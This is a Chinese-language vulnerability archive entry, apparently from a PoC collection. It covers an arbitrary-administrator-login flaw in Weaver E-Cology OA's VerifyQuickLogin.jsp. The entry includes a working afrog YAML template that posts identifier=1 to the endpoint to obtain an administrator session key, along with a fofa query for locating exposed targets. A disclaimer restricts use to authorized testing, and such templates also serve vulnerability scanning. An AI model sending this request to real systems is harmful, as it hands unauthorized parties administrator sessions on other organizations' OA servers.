---
title: 'e-cology-verify-quick-login-user-login: 泛微OA E-Cology VerifyQuickLogin.jsp 任意管理员登录漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA ECology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-verify-quick-login-user-login.yaml
biupoc_url: https://poc.biu.life/ti/nekqh4h7ysmHHRrjGfHrudnRIizDjzlmnOrZ-8U3_2v-0Xfq_hNB8vvqcApi1qU_Ki-K9lftb6NZCA4QvbfBGKhtjXU07IkVCKU75KUTaIWXvaJYWy7LTfRI3l37iibzS3QXKllNISE2xBdMNplAZakZ5aT-Aw
references:
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20VerifyQuickLogin.jsp%20%E4%BB%BB%E6%84%8F%E7%AE%A1%E7%90%86%E5%91%98%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
- https://zhuanlan.zhihu.com/p/562336905
- https://avd.aliyun.com/detail?id=AVD-2022-1395690
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/EcologyAudit.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
---

# e-cology-verify-quick-login-user-login: 泛微OA E-Cology VerifyQuickLogin.jsp 任意管理员登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nekqh4h7ysmHHRrjGfHrudnRIizDjzlmnOrZ-8U3_2v-0Xfq_hNB8vvqcApi1qU_Ki-K9lftb6NZCA4QvbfBGKhtjXU07IkVCKU75KUTaIWXvaJYWy7LTfRI3l37iibzS3QXKllNISE2xBdMNplAZakZ5aT-Aw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA ECology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA E-Cology VerifyQuickLogin.jsp文件中存在任意管理员登录漏洞，攻击着通过发送特殊的请求包可以获取管理员Sessionfofa: app="泛微-协同办公OA"

## PoC

```yaml
id: e-cology-verify-quick-login-user-login

info:
  name: 泛微OA E-Cology VerifyQuickLogin.jsp 任意管理员登录漏洞
  author: zan8in
  severity: critical
  description: |-
    泛微OA E-Cology VerifyQuickLogin.jsp文件中存在任意管理员登录漏洞，攻击着通过发送特殊的请求包可以获取管理员Session
    fofa: app="泛微-协同办公OA"
  tags: ecology,sqli
  created: 2023/06/23

rules:
  r0:
    request:
      method: POST
      path: /mobile/plugin/VerifyQuickLogin.jsp
      body: identifier=1&language=1&ipaddress=x.x.x.x
    expression: response.status == 200 && response.body.bcontains(b'"sessionkey":') && response.body.bcontains(b'"message":')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-verify-quick-login-user-login-泛微oa-e-cology-verifyquicklogin-jsp-任意管理员登录漏洞.yaml`](../../pocs/2025/2025_e-cology-verify-quick-login-user-login-泛微oa-e-cology-verifyquicklogin-jsp-任意管理员登录漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-verify-quick-login-user-login.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20VerifyQuickLogin.jsp%20%E4%BB%BB%E6%84%8F%E7%AE%A1%E7%90%86%E5%91%98%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
- https://zhuanlan.zhihu.com/p/562336905
- https://avd.aliyun.com/detail?id=AVD-2022-1395690
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/EcologyAudit.md
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
